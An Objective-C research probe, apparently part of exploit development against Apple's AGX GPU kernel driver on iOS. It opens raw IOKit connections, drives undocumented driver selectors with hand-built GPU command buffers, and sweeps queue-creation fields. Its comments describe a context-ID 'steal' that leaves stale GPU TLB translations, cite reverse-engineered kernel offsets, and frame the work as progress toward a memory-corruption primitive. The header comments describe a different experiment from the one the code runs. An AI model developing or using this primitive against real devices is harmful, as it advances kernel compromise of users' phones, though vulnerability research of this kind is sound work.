// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// Session 19 follow-up: the queue TYPE comes from the create-queue config
// (obj+0x810 -> +0x18 becomes queue+0x984, which is pool_alloc's type arg).
// Our sel 6 used an ALL-ZERO 0x410 struct => every queue had the same default
// type, which is why 512 queues showed no capacity cliff.
//
// Here we sweep candidate type fields in the sel 6 input struct and look for:
//   (a) a change in first-submit latency (ctx allocation signature),
//   (b) any nonzero status / pool exhaustion once we scale a NEW type.
// We only READ behaviour; no KRW, no private entitlement.

static int mkQueue(io_connect_t c, uint8_t* cfg, uint64_t* outQid) {
    uint8_t qOut[16]={0}; size_t qSz=16;
    kern_return_t kq=IOConnectCallMethod(c,6,NULL,0,cfg,0x410,NULL,NULL,qOut,&qSz);
    *outQid = *(uint64_t*)qOut;
    return (kq==KERN_SUCCESS && *outQid!=0) ? 0 : -1;
}

static void run(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"qtype.log"] UTF8String],"w");
    logline("QTYPE begin — sweep sel6 config to change queue type\n");
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!dev||!svc){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    RawConn base;
    if(openRaw(svc,&base)!=0){logline("openRaw fail\n");fclose(lf);_exit(1);}
    logline("base qid=%llu ridA=%u ridB=%u rec=%llu\n",
            (unsigned long long)base.qid,base.ridA,base.ridB,(unsigned long long)r0);

    // Sweep: put small type values at several plausible u32 offsets in the
    // 0x410 create struct, and report first-submit latency + status.
    const int offs[]={0,4,8,12,16,20,24,28,32,0x40,0x80,0x100};
    const int N_OFF=sizeof(offs)/sizeof(offs[0]);
    for(int oi=0;oi<N_OFF;oi++){
        for(int tv=1;tv<=3;tv++){
            uint8_t cfg[0x410]={0};
            *(uint32_t*)(cfg+offs[oi])=(uint32_t)tv;
            uint64_t qid=0;
            if(mkQueue(base.c,cfg,&qid)!=0){
                logline("off=%#x type=%d -> queue create FAILED\n",offs[oi],tv);
                continue;
            }
            uint64_t nsIn[2]={0x100,0x28}; uint8_t nOut[16]={0}; size_t nSz=16;
            IOConnectCallMethod(base.c,14,nsIn,2,NULL,0,NULL,NULL,nOut,&nSz);
            uint64_t nqid=*(uint32_t*)(nOut+8);
            uint64_t bIn[2]={qid,nqid};
            IOConnectCallMethod(base.c,24,bIn,2,NULL,0,NULL,NULL,NULL,NULL);
            id<MTLSharedEvent> ev=[dev newSharedEvent];
            uint32_t p=*(uint32_t*)((char*)(__bridge void*)ev+8);
            RawConn tmp=base; tmp.qid=qid;
            double t0=nowUs();
            uint64_t st=submitSignal(&tmp,p,7000+oi*4+tv);
            double lat=nowUs()-t0;
            int sig=0; for(int i=0;i<25;i++){usleep(8000); if(ev.signaledValue>=7000+oi*4+tv){sig=1;break;}}
            logline("off=%#x type=%d qid=%llu -> status=%llu lat=%.1fus signaled=%d\n",
                    offs[oi],tv,(unsigned long long)qid,(unsigned long long)st,lat,sig);
        }
    }
    uint64_t r1=readRecoveryCount();
    logline("recovery %llu->%llu delta=%lld\n",(unsigned long long)r0,(unsigned long long)r1,(long long)(r1-r0));
    logline("QTYPE done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
